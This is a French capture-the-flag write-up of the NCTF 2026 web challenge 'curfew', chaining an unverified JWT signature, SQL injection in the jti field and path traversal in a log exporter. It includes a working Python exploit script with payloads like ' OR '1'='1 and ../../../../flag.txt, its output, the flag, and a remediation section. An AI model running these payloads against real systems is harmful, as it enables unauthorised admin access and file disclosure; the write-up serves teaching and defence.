---
title: "NCTF 2026 : curfew (JWT non vérifié + SQLi + LFI)"
description: "Un JWT dont la signature n'est pas vérifiée, une injection SQL et une LFI, enchaînés jusqu'au flag."
date: 2026-11-30 11:30:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, web]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | NCTF 2026 (CTF national du Togo) |
| **Catégorie** | Web (medium, ~91 pts) |
| **Flag** | `NCTF{1496f48591ec307d9ac3c175}` |
| **Résolu par** | **5KY11D01** |

---

![curfew : aperçu](/assets/img/posts/nctf/nctf-curfew-01-brief.svg){: .shadow .rounded-10 }


### Write-up de curfew

Le service informatique d'un établissement affirme avoir « coupé » la session d'un élève pendant un examen, pourtant l'élève se reconnecte avec des privilèges toujours plus élevés. Objectif : se faire passer pour l'admin alors qu'on est un simple élève, puis lire le fichier du flag. Trois failles s'enchaînent : la signature du JWT n'est pas vérifiée, le `jti` est injecté en SQL brut, et un outil d'export de logs admin souffre d'un path traversal.

> L'URL d'instance ci-dessous est propre à chaque joueur et éphémère.
{: .prompt-info }

#### Reconnaissance

La connexion pose un cookie `curfew_session`, un JWT `HEADER.PAYLOAD.SIGNATURE` dont le payload est :

```json
{"sub": 123, "jti": "9b1d-...uuid...", "iat": 1731000000}
```

Le rôle (élève/admin) n'est **pas** dans le jeton : le serveur prend le `jti`, le cherche dans une table `sessions`, et lit le rôle côté serveur. Deux découvertes décident du challenge :

1. **La signature du JWT n'est pas vérifiée.** Le serveur fait `jwt.decode(token, options={"verify_signature": False}, algorithms=["HS256"])`, donc n'importe quelle signature bidon est acceptée. Comme `algorithms=["HS256"]` est imposé, l'astuce classique `"alg":"none"` est refusée (une fausse piste).
2. **Le `jti` est concaténé dans du SQL brut**, d'où une injection : `WHERE sessions.jti = '<jti>' AND sessions.revoked = 0`.

Envoyer `jti = ' OR '1'='1` renvoie la première session de la table, celle de l'admin créée au démarrage.

#### Exploitation

Forger un JWT avec une signature bidon et un `jti` injecté, taper `/admin`, puis abuser du path traversal de l'export de logs :

```python
import requests, json, base64, time, re
B = "https://w3i3bm4e6bzpahhq.t.ctf.tg"

def b64(o):
    return base64.urlsafe_b64encode(json.dumps(o, separators=(',', ':')).encode()).rstrip(b'=').decode()

def mk(jti, sub=1):
    h = b64({"alg": "HS256", "typ": "JWT"})
    p = b64({"sub": sub, "jti": jti, "iat": int(time.time())})
    return f"{h}.{p}.AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"   # bidon, non vérifiée

def get(path, jti):
    return requests.get(B + path, cookies={"curfew_session": mk(jti)}, timeout=40, allow_redirects=False)

# 1) accès admin via SQLi dans le jti
r = get("/admin", "' OR '1'='1")
print("[/admin]", r.status_code)                       # 200 -> on est admin
for lk in re.findall(r'/admin/logs/export\?file=[^"\']+', r.text):
    print("link:", lk)

# 2) path traversal / LFI via l'exporteur de logs
for f in ["../../../../flag.txt", "/flag.txt", "../app.py"]:
    r = get("/admin/logs/export?file=" + requests.utils.quote(f), "' OR '1'='1")
    fl = re.search(r'NCTF\{[^}]+\}', r.text)
    print(f, "->", r.status_code, fl.group(0) if fl else r.text[:60])
```

Sortie :

```
[/admin] 200
link: /admin/logs/export?file=platform-2026-10-12.log
../../../../flag.txt -> 200 NCTF{1496f48591ec307d9ac3c175}
/flag.txt -> 200 NCTF{1496f48591ec307d9ac3c175}
../app.py -> 200 import os import sqlite3 import uuid ...
```

`/admin` renvoie 200 (pas 302/403), donc on est admin. L'exporteur lit n'importe quel fichier, dont `flag.txt` et le code source `app.py`. **Flag :** `NCTF{1496f48591ec307d9ac3c175}`

#### La logique et les failles

Un mauvais modèle de confiance, à trois erreurs. (a) Le JWT est décodé sans vérifier la signature, donc le sceau ne sert à rien et n'importe qui peut forger un jeton. (b) Le rôle est lu en base par `jti`, injecté en SQL brut ; `' OR '1'='1` renvoie la session admin. (c) L'export de logs admin prend un nom de fichier non nettoyé, un path traversal / LFI qui lit n'importe quel fichier.

#### Comment corriger toutes les failles

- **Vérifier la signature du JWT :** `jwt.decode(token, SECRET, algorithms=["HS256"])` sans `verify_signature=False`, et rejeter les jetons invalides. Garder le secret long, aléatoire et hors du code.
- **Paramétrer le SQL :** `cursor.execute("... WHERE jti = ? AND revoked = 0", (jti,))`, et valider que `jti` est un UUID d'abord.
- **Corriger le traversal :** allow-list de noms de logs connus, ou `os.path.basename` de l'entrée puis vérifier que le `realpath` résolu reste dans le dossier des logs ; bloquer `..`, chemins absolus, séparateurs.
- **Défense en profondeur :** garder le rôle dans une session serveur signée/chiffrée, appliquer le moindre privilège (l'utilisateur web ne peut pas lire `/flag.txt`), et ne pas exposer le code source.


![curfew : exécution](/assets/img/posts/nctf/nctf-curfew-02-run.svg){: .shadow .rounded-10 }

---

*Challenge résolu par **5KY11D01***
